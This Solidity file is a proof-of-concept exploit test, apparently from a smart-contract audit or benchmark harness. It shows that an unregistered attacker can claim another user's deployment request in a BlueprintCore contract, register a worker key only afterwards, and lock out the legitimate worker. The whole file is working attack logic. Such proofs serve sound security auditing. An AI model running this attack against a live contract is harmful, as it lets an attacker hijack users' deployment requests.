// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_149_L07_r1 is ExhibitHarness {
    address internal constant LEGIT_WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xCAFE);

    function _createRequest(bytes32 pid) internal returns (bytes32 rid) {
        vm.prank(USER);
        rid = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registers before any request is claimed.
        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Two independent deployment requests.
        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 ridA = _createRequest(pidA);
        bytes32 pidB = bytes32(uint256(0xB2));
        bytes32 ridB = _createRequest(pidB);

        // Before attack: legitimate worker can claim a fresh request.
        bytes memory dataA = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector,
            pidA,
            ridA
        );
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("legitWorkerClaim", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker claim failed before attack");

        // Attack: unregistered attacker claims request B.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, ridB);

        // Claim-then-register: attacker only sets a public key after claiming.
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"5678");

        (BlueprintCore.Status status, address assigned) =
            blueprint.requestDeploymentStatus(ridB);
        assertEq(
            uint256(status),
            uint256(BlueprintCore.Status.Pickup),
            "attacker did not pick up request"
        );
        assertEq(assigned, ATTACKER, "attacker not assigned as worker");

        // After attack: legitimate worker cannot claim the fresh request B.
        bytes memory dataB = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector,
            pidB,
            ridB
        );
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("legitWorkerClaim", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker still able to claim after attacker pickup");
    }
}
